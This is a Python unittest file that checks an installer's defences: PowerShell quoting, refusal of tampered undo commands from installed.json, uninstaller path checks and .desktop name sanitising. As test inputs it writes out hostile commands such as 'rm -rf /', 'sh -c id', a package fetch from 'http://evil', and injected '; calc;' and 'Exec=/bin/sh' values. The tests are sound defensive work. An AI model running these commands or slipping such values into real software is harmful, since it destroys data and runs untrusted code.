"""Security checks for the installer: PowerShell quoting, a tampered installed.json, the .desktop entry."""
import json
import os
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))  # script mode: the repo, not the system "installer" package

from installer import runner, trust
from installer.backends import appimage, github_repo
from installer.elevate_win import ps_quote
from installer.ledger import Ledger
from installer.types import Outcome, UndoRecord


class PsQuote(unittest.TestCase):
    def test_curly_quotes_cannot_close_the_string(self):
        # PowerShell reads U+2018 U+2019 U+201A U+201B as quotes too; a file name like this must stay inside the string
        for q in ("'", "\u2018", "\u2019", "\u201a", "\u201b"):
            out = ps_quote(f"a{q}; calc; {q}b")
            body = out[1:-1]
            i = 0
            while i < len(body):  # every quote character in the body comes as a doubled pair
                if body[i] in "'\u2018\u2019\u201a\u201b":
                    self.assertEqual(body[i:i + 2], body[i] * 2, out)
                    i += 2
                else:
                    i += 1

    def test_plain_values_unchanged(self):
        self.assertEqual(ps_quote("C:\\Users\\Me\\a.ttf"), "'C:\\Users\\Me\\a.ttf'")
        self.assertEqual(ps_quote("it's"), "'it''s'")


class ElevatedUndo(unittest.TestCase):
    def test_exact_backend_shapes_pass(self):
        ok = trust.elevated_remove_ok
        self.assertTrue(ok("pacman", "vlc", [["pacman", "-Rs", "--noconfirm", "--", "vlc"]]))
        self.assertTrue(ok("choco", "git", [["choco", "uninstall", "git", "-y", "--no-progress"]]))
        self.assertTrue(ok("flatpak", "org.gnome.Gimp", [["flatpak", "uninstall", "--user", "-y", "--noninteractive", "org.gnome.Gimp"]]))

    def test_planted_commands_refused(self):
        ok = trust.elevated_remove_ok
        self.assertFalse(ok("choco", "git", [["cmd", "/c", "calc"]]))
        self.assertFalse(ok("choco", "git", [["choco", "uninstall", "git", "-y", "--no-progress"], ["cmd", "/c", "calc"]]))
        self.assertFalse(ok("pacman", "vlc", [["sh", "-c", "id > /tmp/x"]]))
        self.assertFalse(ok("pacman", "vlc", [["pacman", "-U", "http://evil/x.pkg.tar.zst"]]))
        self.assertFalse(ok("flatpak", "a.b", [["flatpak", "uninstall", "--user", "-y", "other.app"]]))
        self.assertFalse(ok("font", "x", [["rm", "-rf", "/"]]))   # no elevated kind of its own
        self.assertFalse(ok("pacman", "vlc", []))

    def test_msi_exe_must_be_msiexec_or_in_a_protected_folder(self):
        with mock.patch.dict(os.environ, {"ProgramFiles": "C:\\Program Files", "SystemRoot": "C:\\Windows"}):
            self.assertTrue(trust.elevated_remove_ok("msi", "X", [["msiexec", "/x", "{GUID}", "/qn"]]))
            self.assertTrue(trust.elevated_remove_ok("msi", "X", [["C:\\Program Files\\X\\unins000.exe", "/S"]]))
            self.assertFalse(trust.elevated_remove_ok("msi", "X", [["C:\\Users\\me\\AppData\\Local\\evil.exe"]]))
            self.assertFalse(trust.elevated_remove_ok("msi", "X", [["C:\\Program Files\\..\\Users\\me\\evil.exe"]]))

    def test_installer_remove_refuses_before_running_anything(self):
        ran = []

        class Ctx:
            os = "windows"
            def progress(self, *a, **k): ran.append(("progress", a))
            def run(self, argv, **k): ran.append(argv); return 0, ""

        class Backend:
            kind = "choco"
            def uninstall(self, ctx, undo): ctx.run(undo.remove_argv[0], elevate=undo.elevate); return Outcome(True, "ok")

        with tempfile.TemporaryDirectory() as d:
            led = Ledger(os.path.join(d, "installed.json"))
            inst = runner.Installer(Ctx(), [Backend()], led, None, lambda *a, **k: None)
            bad = UndoRecord("choco", "git", "windows", [["cmd", "/c", "calc"]], elevate=True)
            res = inst.remove(bad)
            self.assertFalse(res.ok)
            self.assertEqual([r for r in ran if r and r[0] != "progress"], [])


class RepoRemove(unittest.TestCase):
    def test_remove_checks_the_command_not_the_note(self):
        with tempfile.TemporaryDirectory() as d:
            class Ctx:
                os = "linux"
                def __init__(self): self.ran = []
                def data_dir(self): return d
                def run(self, argv, **k): self.ran.append(argv); return 0, ""
            ctx = Ctx()
            root = os.path.join(d, "repos")
            os.makedirs(os.path.join(root, "a", "b"))
            be = github_repo.BACKEND if hasattr(github_repo, "BACKEND") else github_repo.GithubRepoBackend()
            # note says "inside", argv says "home": must not run
            evil = UndoRecord("github-repo", "a/b", "linux", [["rm", "-rf", os.path.expanduser("~")]], note=os.path.join(root, "a", "b"))
            self.assertFalse(be.uninstall(ctx, evil).ok)
            self.assertEqual(ctx.ran, [])
            evil2 = UndoRecord("github-repo", "a/b", "linux", [["sh", "-c", "id"]], note=os.path.join(root, "a", "b"))
            self.assertFalse(be.uninstall(ctx, evil2).ok)
            good = UndoRecord("github-repo", "a/b", "linux", [["rm", "-rf", os.path.join(root, "a", "b")]], note=os.path.join(root, "a", "b"))
            self.assertTrue(be.uninstall(ctx, good).ok)
            self.assertEqual(len(ctx.ran), 1)


class DesktopEntry(unittest.TestCase):
    def test_app_name_is_one_line(self):
        self.assertEqual(appimage._one_line("Cool\nExec=/bin/sh -c evil\nApp"), "Cool Exec=/bin/sh -c evil App")
        self.assertNotIn("\n", appimage._one_line("a\r\nb\x00c"))
        self.assertEqual(appimage._one_line("\n"), "App")


if __name__ == "__main__":
    unittest.main()
